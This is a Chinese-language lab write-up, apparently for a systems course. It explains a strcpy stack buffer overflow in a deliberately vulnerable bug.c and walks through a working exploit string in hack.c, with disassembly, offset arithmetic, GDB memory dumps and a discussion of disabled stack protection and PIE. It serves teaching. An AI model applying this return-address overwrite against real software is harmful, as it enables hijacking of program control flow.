# 2.2 一个字符串，怎样改掉函数的返回地址？

[实验三第 2.2 题](../实验三.pdf)要求编译 `bug.c` 和 `hack.c`，反汇编并用 GDB 跟踪程序，最后修改 `code`，让 `outputs` 返回后进入 `hacker`。

仓库里的 [bug.c](bug.c) 与题面相比有几处适配：形参写成 `const char *input`，用 `puts(buffer)` 打印，`main` 先检查参数个数，`hacker` 打印后调用 `exit(0)`。`strcpy` 的复制过程没有变。下面的命令和数值都来自 SSH 服务器上这份代码的一次复核（GCC 13.3.0，GDB 15.0.50）。

## 1. 先读 bug.c：strcpy 没有长度参数

先看 `outputs` 处理输入的地方：

```c
char buffer[16];
strcpy(buffer, input);
puts(buffer);
```

`main` 调用的是 `outputs(argv[1])`。`argv[1]` 是 `char *`，所以 `input` 收到的是字符串首字符的地址。`strcpy(buffer, input)` 从 `input` 指向的位置开始，一个字节一个字节地写进 `buffer`，直到读到源字符串里的 `'\0'`。它的参数只有源地址和目标地址，没有目标数组的长度。

16 字节的数组因此只能放 15 字节内容和最后的 `'\0'`。输入一旦有 16 字节内容，加上结束标记就要写 17 字节，已经越过了 `buffer`。在仓库根目录先把程序编出来，用普通输入看一次：

```sh
cd labs/lab03
make -B build/t02-stack-and-control-flow/bug build/t02-stack-and-control-flow/hack
cd build/t02-stack-and-control-flow
./bug abc
```

最后一行应当打印 `abc`。后面都从这个 `build/t02-stack-and-control-flow` 目录执行命令。正常输入能回显，只说明打印正常；它还没有回答“最多能写多长”。

## 2. 把输入从 15 个字符增加到 16 个

这一次先看长度。15 个字符加上结束标记，正好占满数组：

```text
$ ./bug ABCDEFGHIJKLMNO
ABCDEFGHIJKLMNO
```

换成 16 个字符，再检查退出状态：

```text
$ ./bug ABCDEFGHIJKLMNOP; echo "exit=$?"
ABCDEFGHIJKLMNOP
exit=0
```

16 个字符加上结束标记一共 17 字节，程序却照常回显并返回 0。再看更长的输入：

```text
$ ./bug AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA; echo "exit=$?"
exit=139
```

这次 shell 报告 139，也就是 `128 + 11`：进程被信号 11（SIGSEGV）终止了。为什么 16 个字符时看不出问题？多出来的那个 `'\0'` 落进了 `buffer` 后面的空闲栈空间，还没碰到决定函数返回地址的槽。屏幕上打印了多少，只取决于 `puts` 在内存里找到的 `'\0'`；它不会回头检查复制时有没有越界。

所以现在要追踪的不是“还能打印多长”，而是：**多写的那部分到底覆盖了栈上的哪些位置？**

## 3. 找到 buffer 和返回地址之间的距离

回到 `labs/lab03` 目录查看 `outputs`：

```sh
cd ../..
objdump -M att --no-show-raw-insn --disassemble=outputs ./build/t02-stack-and-control-flow/bug
```

本次构建里，与栈帧有关的是：

```asm
080491c4 <outputs>:
 80491c4: push   %ebp
 80491c5: mov    %esp,%ebp
 80491c7: push   %ebx
 80491c8: sub    $0x14,%esp
 ...
 80491dc: lea    -0x18(%ebp),%eax
 ...
 80491f8: mov    -0x4(%ebp),%ebx
 80491fb: leave
 80491fc: ret
```

`push %ebp` 保存调用者的帧指针，`mov %esp,%ebp` 把当前栈帧的基准设为新的 `%ebp`。`push %ebx` 把原来的 `%ebx` 存到 `%ebp-4`，`sub $0x14,%esp` 再预留 20 字节。传目标地址给 `strcpy` 时用的是 `lea -0x18(%ebp)`，所以 `buffer` 从 `%ebp-0x18` 开始，占 16 字节。剩下的 4 字节空隙之后，才是保存的寄存器和返回地址：

| 从 `%ebp` 往高地址数 | 大小 | 内容 |
| --- | ---: | --- |
| `-0x18` 到 `-0x09` | 16 字节 | `buffer` |
| `-0x08` 到 `-0x05` | 4 字节 | 编译器留下的对齐空隙 |
| `-0x04` 到 `-0x01` | 4 字节 | 保存的 `%ebx` |
| `%ebp` 自身 | 4 字节 | 保存的调用者 `%ebp` |
| `%ebp+4` | 4 字节 | 返回地址 |

函数结尾的 `mov -0x4(%ebp),%ebx` 先恢复 `%ebx`。接着 `leave` 先把 `%esp` 设为 `%ebp`，再弹出旧 `%ebp`；这时 `%esp` 指向原栈帧的 `%ebp+4`，`ret` 就从 `%esp` 所指的位置弹出返回地址。算一下，从 `buffer` 开头到返回地址是 `16 + 4 + 4 + 4 = 28` 字节，即 `0x1c`。

`buffer` 是自动局部变量，只在这次 `outputs` 调用中存在，函数返回后它的存储期就结束了。栈帧里的保存寄存器和返回地址不是 C 变量，却与数组相邻。只要从 `buffer` 开始连续写，越过 28 字节后改到的就是 `ret` 要取的那四个字节。

## 4. 把 hacker 的地址放进字符串

返回地址处原来保存的是 `main` 中 `call outputs` 的下一条指令地址。我们可以把它换成程序里已有的 `hacker`。先查出地址：

```sh
objdump -M att -d ./build/t02-stack-and-control-flow/bug | grep '<hacker>:'
```

输出以 `08049196 <hacker>:` 开头。本次链接用了 `-no-pie`，所以这个代码地址是固定的。IA-32 按小端序存这个 32 位地址：最低的字节先放，内存中就是 `96 91 04 08`。

[hack.c](hack.c) 把这三部分拼进同一个字符串：

```c
char code[] = "0123456789ABCDEFXXXXXXXXXXXX"
              "\x96\x91\x04\x08"
              "\x00";
```

前面的 28 个字符依次覆盖 `buffer`、4 字节空隙、保存的 `%ebx` 和保存的 `%ebp`；接下来的 4 个字节落在 `%ebp+4`，正好替换返回地址。最后的 `\x00` 让 `strcpy` 在写完这四个字节后停下。

`hack.c` 没有自己去改写 `outputs` 的栈。它把 `arg[0]` 设为 `./bug`，把 `arg[1]` 设为 `code`，然后调用 `execve`。换成 `bug` 以后，`main` 收到的 `argv[1]` 就是这个 33 字节的字符数组，和前面用普通输入触发的是同一条复制路径。

## 5. 运行一次，并在 GDB 中看到返回地址改变

先回到可执行文件所在的目录，再运行 `./hack`：

```sh
cd build/t02-stack-and-control-flow
```

进程以状态 0 退出，最后一行是 `being hacked`。第一行看起来会有乱码，因为 `puts(buffer)` 会把后面那四个地址字节也打印出来。用 `xxd` 看原始字节：

```text
$ ./hack | xxd -g1
00000000: 30 31 32 33 34 35 36 37 38 39 41 42 43 44 45 46
00000010: 58 58 58 58 58 58 58 58 58 58 58 58 96 91 04 08
00000020: 0a 62 65 69 6e 67 20 68 61 63 6b 65 64 0a
```

第一行的 28 个可打印字符后面，紧接着就是 `96 91 04 08`；第二行是 `being hacked\n`。现在用 GDB 看返回地址是不是真的变了：

```gdb
$ gdb -q ./hack
(gdb) set pagination off
(gdb) catch exec
(gdb) run
(gdb) break bug.c:14
(gdb) break *0x08049196
(gdb) continue
(gdb) p/x &buffer
$1 = 0xffffddd0
(gdb) p/x $ebp
$2 = 0xffffdde8
```

`catch exec` 停在 `hack` 换成 `bug` 的时刻，此时程序已经是 `bug`，所以可以按源码行和符号设断点。这一次 `$ebp - &buffer` 是 `0x18`，再算上到返回地址的 4 字节，距离仍是 `0x1c`。这个绝对地址只属于这一次运行；下次地址可能变化，但 28 字节的差值来自同一个函数里的相对位置。

在 `strcpy` 真正执行之前，先看三个槽；执行 `next` 让这一行完成以后，再看一次：

| 查看位置 | `strcpy` 前 | `strcpy` 后 | 槽的含义 |
| --- | ---: | ---: | --- |
| `x/wx $ebp-4` | `0xf7f93e34` | `0x58585858` | 保存的 `%ebx` |
| `x/wx $ebp` | `0xffffde08` | `0x58585858` | 保存的 `%ebp` |
| `x/wx $ebp+4` | `0x08049259` | `0x08049196` | 返回地址 |

`0x58585858` 就是四个 `X`。`strcpy` 完成时，保存的 `%ebx`、`%ebp` 和返回地址都已被改写。再执行 `x/36bx &buffer`，能看到前 28 字节是填充字符，接着是 `96 91 04 08`，`00` 在偏移 32 处。

这时执行 `continue`。`outputs` 会先执行 `puts(buffer)`，然后才走 `mov -0x4(%ebp),%ebx; leave; ret`：

- `mov -0x4(%ebp),%ebx` 把被覆盖的 `0x58585858` 装入 `%ebx`。
- `leave` 弹出被覆盖的 `%ebp`，所以此时 `%ebp` 也是 `0x58585858`。
- `ret` 从 `%esp` 所指的槽取出 `0x08049196`，下一条指令就是 `hacker` 的第一条指令。

GDB 停在 `0x08049196` 时，`$eip` 是这个地址，`$ebp` 和 `$ebx` 都还是 `0x58585858`。`hacker` 的序言先做 `push %ebp`、`mov %esp,%ebp`，重新建立一个可用的帧指针；随后调用 `__x86.get_pc_thunk.bx`，重新取得 `%ebx` 所需的地址。它打印 `being hacked`，再调用 `exit(0)`，不会从那个已经被改坏的帧返回，所以进程最后仍正常退出。

## 6. 最后解释：为什么这些保护没有拦住它

查看 [lab03 的 Makefile](../Makefile)：`bug` 带的 `-fno-stack-protector` 关闭了栈保护。若在数组和返回地址之间放入栈金丝雀（stack canary），函数返回前会检查它是否被改写，发现不符就终止程序；这份 `bug` 的栈帧里没有这个检查。

`-no-pie` 让 `hacker` 的地址固定下来。要是链接成 PIE，代码段会随着加载位置改变，`code` 里写死的 `0x08049196` 就不能照搬。`-O0` 让这次栈布局更容易观察，但偏移始终由编译器、ABI 和选项共同决定，调用约定本身并不保证一定是 28 字节。

再看地址和内存权限：

- 服务器启用了 ASLR（`/proc/sys/kernel/randomize_va_space` 为 2）。这次只使用同一栈帧内的相对距离，不需要知道 `buffer` 的绝对地址，所以 ASLR 没有妨碍这次改写。
- `readelf -W -l ./bug | grep GNU_STACK` 显示栈的权限是 `RW`，没有 `E`，本次构建也没有加 `-z execstack`。这里没有把新指令写进栈再执行；只是把返回地址改成了程序本来就有的 `hacker`。

C 标准只允许在对象范围内写入，越过 `buffer` 属于未定义行为。上面看到的崩溃或跳转是这份源码、这个编译器和这些选项下的结果，换一个环境就要重新检查地址和布局。

> 附注：当前 [lab03 的 Makefile](../Makefile) 中，`check` 仍按旧版 `hack` 的命令行接口传入地址，并从 `labs/lab03` 目录运行它；这份 `hack.c` 不读取那个参数，而且它的 `execve` 使用的是相对路径 `./bug`。所以 `make check` 会返回 0，却不会真正进入 `hacker`。这里的验证使用上面的直接命令。
